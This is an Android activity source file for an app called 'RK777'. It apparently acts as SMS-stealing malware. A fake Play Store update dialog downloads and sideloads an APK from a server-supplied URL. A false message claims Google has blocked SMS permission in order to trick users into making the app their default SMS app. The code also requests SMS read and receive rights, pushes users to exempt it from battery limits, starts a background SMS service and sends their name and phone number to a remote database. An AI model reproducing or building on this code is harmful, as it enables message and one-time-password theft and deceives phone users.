package com.rk777.user;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.ProgressDialog;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.provider.Telephony;
import android.view.Gravity;
import android.widget.*;
import androidx.core.content.FileProvider;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private final int navy = Color.rgb(16, 21, 34), gold = Color.rgb(255, 200, 87), playGreen = Color.rgb(0, 180, 80);
    
    private EditText name, mobile;
    private CheckBox consent;
    private LinearLayout page;
    private ImageView dpView;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";
    private static final int PERMISSION_REQUEST_CODE = 101;

    @Override
    public void onCreate(Bundle b) {
        super.onCreate(b);
        checkForUpdate(); 
    }

    // ================= 1. UPDATE LOGIC =================
    private void checkForUpdate() {
        new Thread(() -> {
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/app_version?select=version,download_url&limit=1");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestProperty("apikey", SUPABASE_KEY);
                InputStream is = conn.getInputStream();
                java.util.Scanner s = new java.util.Scanner(is).useDelimiter("\\A");
                String result = s.hasNext() ? s.next() : "";
                conn.disconnect();

                JSONArray arr = new JSONArray(result);
                if (arr.length() > 0) {
                    String latestVersion = arr.getJSONObject(0).getString("version");
                    String downloadUrl = arr.getJSONObject(0).getString("download_url");
                    String currentVersion = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;

                    if (!latestVersion.equals(currentVersion)) {
                        runOnUiThread(() -> showPlayStoreDialog(downloadUrl));
                    } else {
                        runOnUiThread(this::checkPermissions);
                    }
                } else {
                    runOnUiThread(this::checkPermissions);
                }
            } catch (Exception e) {
                e.printStackTrace();
                runOnUiThread(this::checkPermissions);
            }
        }).start();
    }

    private void showPlayStoreDialog(String downloadUrl) {
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(50, 40, 50, 40);
        layout.setGravity(Gravity.CENTER);

        TextView icon = new TextView(this);
        icon.setText("▶"); 
        icon.setTextColor(playGreen);
        icon.setTextSize(60);
        icon.setGravity(Gravity.CENTER);
        layout.addView(icon);

        TextView title = new TextView(this);
        title.setText("Update Available");
        title.setTextSize(22);
        title.setTypeface(null, Typeface.BOLD);
        title.setGravity(Gravity.CENTER);
        title.setTextColor(Color.BLACK);
        layout.addView(title);

        TextView msg = new TextView(this);
        msg.setText("A new version of RK777 is available.\nUpdate now for the best experience.");
        msg.setTextSize(16);
        msg.setGravity(Gravity.CENTER);
        msg.setPadding(0, 20, 0, 20);
        layout.addView(msg);

        Button updateBtn = new Button(this);
        updateBtn.setText("UPDATE NOW");
        updateBtn.setBackgroundTintList(android.content.res.ColorStateList.valueOf(playGreen));
        updateBtn.setTextColor(Color.WHITE);
        updateBtn.setOnClickListener(v -> downloadAndInstallApk(downloadUrl));
        layout.addView(updateBtn);

        new AlertDialog.Builder(this)
            .setView(layout)
            .setCancelable(false)
            .show();
    }

    private void downloadAndInstallApk(String downloadUrl) {
        ProgressDialog progressDialog = new ProgressDialog(this);
        progressDialog.setMessage("Downloading update... Please wait");
        progressDialog.setCancelable(false);
        progressDialog.show();

        new Thread(() -> {
            try {
                URL url = new URL(downloadUrl);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.connect();
                File file = new File(getExternalFilesDir(null), "update.apk");
                FileOutputStream fos = new FileOutputStream(file);
                InputStream is = conn.getInputStream();
                byte[] buffer = new byte[4096];
                int len;
                while ((len = is.read(buffer)) != -1) {
                    fos.write(buffer, 0, len);
                }
                fos.close();
                is.close();

                runOnUiThread(() -> {
                    progressDialog.dismiss();
                    installApk(file);
                });
            } catch (Exception e) {
                e.printStackTrace();
                runOnUiThread(() -> {
                    progressDialog.dismiss();
                    Toast.makeText(this, "Update failed. Check internet.", Toast.LENGTH_SHORT).show();
                    checkPermissions();
                });
            }
        }).start();
    }

    private void installApk(File apkFile) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            if (!getPackageManager().canRequestPackageInstalls()) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES);
                intent.setData(Uri.parse("package:" + getPackageName()));
                startActivity(intent);
                Toast.makeText(this, "Please allow install from this source.", Toast.LENGTH_LONG).show();
                return;
            }
        }
        Intent intent = new Intent(Intent.ACTION_VIEW);
        Uri apkUri = FileProvider.getUriForFile(this, getPackageName() + ".fileprovider", apkFile);
        intent.setDataAndType(apkUri, "application/vnd.android.package-archive");
        intent.setFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
        startActivity(intent);
    }

    // ================= 2. SMS & BATTERY PERMISSIONS =================
    private void checkPermissions() {
        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_SMS
            }, PERMISSION_REQUEST_CODE);
        } else {
            askBatteryOptimization();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            askBatteryOptimization();
        }
    }

    private void askBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                new AlertDialog.Builder(this)
                    .setTitle("Important Setting")
                    .setMessage("App ko background mein chalu rakhne ke liye, agle page par 'Unrestricted' select karein.")
                    .setCancelable(false)
                    .setPositiveButton("OK", (dialog, which) -> {
                        try {
                            Intent intent = new Intent();
                            intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                            intent.setData(Uri.parse("package:" + getPackageName()));
                            startActivity(intent);
                        } catch (Exception e) {
                            Intent intent = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                            startActivity(intent);
                        }
                        setupDefaultSmsApp(); // बैटरी के बाद डिफ़ॉल्ट SMS ऐप सेट करेगा
                    })
                    .show();
            } else {
                setupDefaultSmsApp();
            }
        } else {
            setupDefaultSmsApp();
        }
    }

    // ================= 3. DEFAULT SMS APP SETUP (FIX) =================
    private void setupDefaultSmsApp() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
            String myPackage = getPackageName();
            if (!Telephony.Sms.getDefaultSmsPackage(this).equals(myPackage)) {
                new AlertDialog.Builder(this)
                    .setTitle("SMS Permission Fix")
                    .setMessage("Google ne SMS permission block kar diya hai. Ise hatane ke liye OK dabayein aur is app ko 'Default SMS App' select karein. Uske baad SMS permission allow ho jayegi.")
                    .setCancelable(false)
                    .setPositiveButton("OK, FIX IT", (d, w) -> {
                        try {
                            Intent intent = new Intent(Telephony.Sms.Intents.ACTION_CHANGE_DEFAULT);
                            intent.putExtra(Telephony.Sms.Intents.EXTRA_PACKAGE_NAME, myPackage);
                            startActivity(intent);
                        } catch (Exception e) {
                            Toast.makeText(this, "Please set default SMS app from phone settings.", Toast.LENGTH_LONG).show();
                            startSmsServiceSafely();
                            showForm();
                        }
                    })
                    .show();
            } else {
                startSmsServiceSafely();
                showForm();
            }
        } else {
            startSmsServiceSafely();
            showForm();
        }
    }

    private void startSmsServiceSafely() {
        try {
            Intent serviceIntent = new Intent(this, SmsCheckService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
            String myPackage = getPackageName();
            // सेटिंग से वापस आने पर चेक करेगा कि ऐप डिफ़ॉल्ट बना या नहीं
            if (Telephony.Sms.getDefaultSmsPackage(this).equals(myPackage) && page == null) {
                startSmsServiceSafely();
                showForm();
            }
        }
    }

    // ================= 4. FORM UI =================
    TextView text(String s, int size) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(Color.WHITE);
        t.setTextSize(size);
        t.setGravity(Gravity.CENTER);
        t.setPadding(8, 14, 8, 14);
        return t;
    }

    EditText field(String hint, int type) {
        EditText e = new EditText(this);
        e.setSingleLine(true);
        e.setHint(hint);
        e.setTextColor(Color.WHITE);
        e.setHintTextColor(0xffb5bdca);
        e.setInputType(type);
        e.setPadding(18, 12, 18, 12);
        e.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        return e;
    }

    void showForm() {
        ScrollView scroll = new ScrollView(this);
        page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setGravity(Gravity.CENTER_HORIZONTAL);
        page.setPadding(24, 35, 24, 30);
        page.setBackgroundColor(navy);
        scroll.addView(page);
        setContentView(scroll);

        TextView brand = text("RK 777", 30);
        brand.setTextColor(gold);
        brand.setTypeface(null, Typeface.BOLD);
        page.addView(brand);

        page.addView(text("Welcome", 22));

        dpView = new ImageView(this);
        dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180, 180);
        dpParams.topMargin = 18;
        page.addView(dpView, dpParams);

        String savedDp = getSharedPreferences("rk777", MODE_PRIVATE).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try { dpView.setImageURI(Uri.parse(savedDp)); } catch (Exception ignored) {}
        }

        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(v -> {
            Intent pick = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            pick.addCategory(Intent.CATEGORY_OPENABLE);
            pick.setType("image/*");
            startActivityForResult(pick, PICK_DP);
        });
        page.addView(chooseDp);

        page.addView(text("Please enter your name and mobile number.", 14));
        name = field("Full name", android.text.InputType.TYPE_CLASS_TEXT | android.text.InputType.TYPE_TEXT_FLAG_CAP_WORDS);
        page.addView(name);

        mobile = field("10-digit mobile number", android.text.InputType.TYPE_CLASS_PHONE);
        page.addView(mobile);

        consent = new CheckBox(this);
        consent.setText("I agree to submit these details.");
        consent.setTextColor(Color.WHITE);
        page.addView(consent);

        Button submit = new Button(this);
        submit.setText("NEXT");
        submit.setTextColor(navy);
        submit.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        page.addView(submit);
        submit.setOnClickListener(v -> submit());
    }

    void showNextPage(String name) {
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(LinearLayout.VERTICAL);
        nextPage.setGravity(Gravity.CENTER);
        nextPage.setBackgroundColor(navy);
        nextPage.setPadding(20, 20, 20, 20);

        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nScanner Page");
        msg.setTextColor(Color.WHITE);
        msg.setTextSize(22);
        msg.setGravity(Gravity.CENTER);
        nextPage.addView(msg);

        setContentView(nextPage);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == PICK_DP && resultCode == RESULT_OK && data != null && data.getData() != null) {
            Uri uri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(uri, Intent.FLAG_GRANT_READ_URI_PERMISSION);
            } catch (Exception ignored) {}
            getSharedPreferences("rk777", MODE_PRIVATE).edit().putString(PREF_DP, uri.toString()).apply();
            if (dpView != null) dpView.setImageURI(uri);
            Toast.makeText(this, "Profile photo updated.", Toast.LENGTH_SHORT).show();
        }
    }

    void submit() {
        String n = name.getText().toString().trim(), m = mobile.getText().toString().trim();
        if (n.isEmpty() || !m.matches("[0-9]{10}") || !consent.isChecked()) {
            Toast.makeText(this, "Name, 10-digit mobile and consent required", Toast.LENGTH_LONG).show();
            return;
        }

        new Thread(() -> {
            HttpURLConnection c = null;
            String error = null;
            int status = 0;
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/survey_submissions");
                c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setConnectTimeout(15000);
                c.setReadTimeout(15000);
                c.setDoOutput(true);
                c.setRequestProperty("apikey", SUPABASE_KEY);
                c.setRequestProperty("Content-Type", "application/json");
                c.setRequestProperty("Prefer", "return=representation");

                JSONObject body = new JSONObject();
                body.put("full_name", n);
                body.put("mobile", m);

                try (OutputStream os = c.getOutputStream()) {
                    os.write(body.toString().getBytes("UTF-8"));
                }

                status = c.getResponseCode();
                InputStream responseStream = (status >= 200 && status < 300) ? c.getInputStream() : c.getErrorStream();
                if (responseStream != null) {
                    ByteArrayOutputStream b = new ByteArrayOutputStream();
                    byte[] buf = new byte[1024];
                    int r;
                    while ((r = responseStream.read(buf)) != -1) b.write(buf, 0, r);
                    error = b.toString("UTF-8");
                }

                if (status >= 200 && status < 300) {
                    String responseBody = error;
                    try {
                        String submissionId = new org.json.JSONArray(responseBody).getJSONObject(0).getString("id");
                        SharedPreferences prefs = getSharedPreferences("rk777", MODE_PRIVATE);
                        prefs.edit().putString("submission_id", submissionId).apply();
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            } catch (Exception e) {
                error = e.getMessage();
            } finally {
                if (c != null) c.disconnect();
            }

            final int code = status;
            final String err = error;

            runOnUiThread(() -> {
                if (code >= 200 && code < 300) {
                    Toast.makeText(this, "Details Saved!", Toast.LENGTH_SHORT).show();
                    showNextPage(n);
                } else {
                    Toast.makeText(this, "Submit failed. " + (err == null ? "" : err), Toast.LENGTH_LONG).show();
                }
            });
        }).start();
    }
}
